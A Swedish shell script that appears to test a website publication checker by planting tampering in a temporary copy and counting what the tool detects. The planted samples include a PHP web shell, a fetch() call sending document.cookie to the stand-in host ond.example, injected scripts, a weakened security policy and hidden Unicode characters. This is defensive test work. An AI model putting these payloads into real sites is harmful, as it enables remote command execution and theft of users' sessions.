#!/bin/sh
# PoC för publiceringskontrollen (R05): visar att verktyget upptäcker
# manipulation. Allt sker i en tillfällig katalog; förrådet ändras inte.
#   docs/poc/verktyg.sh TILLFÄLLIG_KATALOG
set -e
ROT="$(cd "$(dirname "$0")/../.." && pwd)"; T="$1"
rm -rf "$T"; mkdir -p "$T/kopia" "$T/forrad"
VERKTYG="$ROT/verktyg/kontrollera_publicering.py"
. "$ROT/docs/poc/referenser.env"

# Kör verktyget och jämför antalet avvikelser med det väntade. Skriptet
# slutar med felkod om något avsnitt ger ett annat antal.
FEL=0
kor() {
  vantat="$1"; shift
  ut=$("$@" 2>/dev/null) || true
  printf '%s\n' "$ut"
  fick=$(printf '%s\n' "$ut" | sed -n 's/.* \([0-9][0-9]*\) avvikelser\.$/\1/p' | tail -1)
  if [ "$fick" != "$vantat" ]; then echo "FEL  väntat $vantat avvikelser, fick ${fick:-inget}"; FEL=$((FEL + 1)); fi
}

echo '== --katalog: oförändrad kopia av publika filer'
# Listan över publika filer kommer från verktyget, så att den bara finns på ett ställe.
python3 "$VERKTYG" --lista | (cd "$ROT" && tr '\n' '\0' | xargs -0 cp --parents -t "$T/kopia")
kor 0 python3 "$VERKTYG" --katalog "$T/kopia"

echo '== --katalog: inplanterad fil, ändrat skript, borttagen fil'
printf '<?php system($_GET[0]);' > "$T/kopia/bilder/x.php"
printf '\nfetch("https://ond.example/?"+document.cookie)\n' >> "$T/kopia/js/main.js"
rm "$T/kopia/robots.txt"
kor 3 python3 "$VERKTYG" --katalog "$T/kopia"

echo '== --lokalt: ren kopia av arbetskopian'
git clone -q "$ROT" "$T/forrad"
# Klonen ska spegla arbetskopian, även oincheckade ändringar. Annars provas
# senaste incheckningen och dess version av verktyget.
# tar och inte cp --parents: cp 9.4 vägrar skriva över filer i klonen
# ("File exists") när en ny, ännu inte incheckad mapp skapas i samma körning.
(cd "$ROT" && git ls-files -z | tar --null -T - -cf -) | tar -xf - -C "$T/forrad"
cd "$T/forrad"
git add -A && git -c user.name=prov -c user.email=prov@example.invalid commit -qm arbetskopian --allow-empty
kor 0 python3 verktyg/kontrollera_publicering.py --lokalt

echo '== --lokalt: nio planterade fel'
python3 - <<'E'
import re
def ed(p, f):
    s = open(p, encoding='utf-8').read(); t = f(s); assert t != s, p
    open(p, 'w', encoding='utf-8').write(t)
ed('artiklar.html', lambda s: s.replace("default-src 'none'", "default-src 'self'", 1))
ed('404.html', lambda s: s.replace('content="no-referrer"', 'content="origin"'))
ed('index.html', lambda s: s.replace('</body>', '<script>alert(1)</script><img src="https://ond.example/x.png"></body>'))
ed('js/main.js', lambda s: s + "\n/* innerHTML i en kommentar ska inte larma */\ndocument.body.innerHTML = x;\n")
ed('css/style.css', lambda s: s + "\na{background:url(https://ond.example/s)}\n")
ed('bilder/logo.svg', lambda s: s.replace('<defs>', '<script>1</script><defs>', 1))
ed('leverantorsinfo.html', lambda s: s.replace('<h1', '\u202e<h1', 1))
ed('sitemap.xml', lambda s: s.replace('artiklar.html</loc>', 'finns-inte.html</loc>', 1))
ed('.well-known/security.txt', lambda s: re.sub(r'Expires: \S+', 'Expires: 2026-11-20T00:00:00.000Z', s))
E
git add -A
kor 11 python3 verktyg/kontrollera_publicering.py --lokalt

echo '== --lokalt: planterade dubbletter och motsägelser'
git reset -q --hard
python3 - <<'E2'
import re
def ed(p, f):
    s = open(p, encoding='utf-8').read(); t = f(s); assert t != s, p
    open(p, 'w', encoding='utf-8').write(t)
# Ett lager i .htaccess får en lucka som det andra inte har.
ed('.htaccess', lambda s: s.replace('|kdbx|map|php|phps|phtml|phar)|~)$"', '|map|php|phps|phtml|phar)|~)$"', 1))
ed('.htaccess', lambda s: s.replace('(test|docs|verktyg|__pycache__|node_modules)(/|$) - [NC,R=404,L]', '(test|verktyg|__pycache__|node_modules)(/|$) - [NC,R=404,L]', 1))
# En färg utanför paletten och ett tema som saknar en variabel.
ed('css/style.css', lambda s: s + '\n.ny { color: #123456; }\n')
def utan_btn_ink(s):
    i = s.index('.pa-papper {'); j = s.index('  --btn-ink:', i)
    return s[:j] + s[s.index('\n', j) + 1:]
ed('css/style.css', utan_btn_ink)
# Panelens text ändras på ett ställe men inte på det andra.
ed('js/situationer.js', lambda s: s.replace('minst en gång per år', 'minst två gånger per år', 1))
ed('index.html', lambda s: s.replace('<option value="val-3">Vi vill få ordning på säkerheten</option>', '<option value="val-3">Ordning och reda</option>', 1))
# Sidfoten på en artikel får en länk som de andra sidorna inte har.
ed('artiklar/cyberhygien-fem-vanor.html', lambda s: s.replace('</footer>', '<a href="ny.html">Ny</a></footer>', 1))
# Delningsmetadata saknas, canonical pekar fel.
ed('artiklar/lagspelare-i-ett-stort-lag.html', lambda s: re.sub(r'  <meta property="og:title"[^>]*>\n', '', s, count=1))
ed('artiklar/losenordshanterare-kom-igang.html', lambda s: s.replace('artiklar/losenordshanterare-kom-igang.html">', 'artiklar/annan.html">', 1))
# Standardexemplet ändras i datafilen men inte i tjänstesidans HTML.
ed('js/prioriteringar.js', lambda s: s.replace('{ namn: "Automatiska säkerhetsuppdateringar", effekt: 5, kostnad: 1,', '{ namn: "Automatiska säkerhetsuppdateringar", effekt: 5, kostnad: 3,', 1))
# Ett element vars id skuggar datafilens globala konstant (DOM clobbering).
ed('index.html', lambda s: s.replace('<main id="innehall"', '<span id="PRIORITERINGAR"></span><main id="innehall"', 1))
# Ett taggtecken (U+E0041), som en uppräknad lista över dolda tecken missar.
ed('integritetspolicy.html', lambda s: s.replace('<h1', '\U000E0041<h1', 1))
E2
git add -A
kor 16 python3 verktyg/kontrollera_publicering.py --lokalt


echo "== --lokalt med verktyget från $FORE_STADNING (före kodstädningen): samma planterade fel"
git show "$FORE_STADNING":verktyg/kontrollera_publicering.py > verktyg/kontrollera_publicering.py
# .github/ kom till efter den versionen, som därför räknar arbetsflödet som
# publik fil med spärrad ändelse. Det hör inte till det som provas här.
git rm -rq --ignore-unmatch .github
kor 0 python3 verktyg/kontrollera_publicering.py --lokalt

echo "verktyg.sh: $FEL avsnitt med annat antal avvikelser än väntat"
[ "$FEL" -eq 0 ]
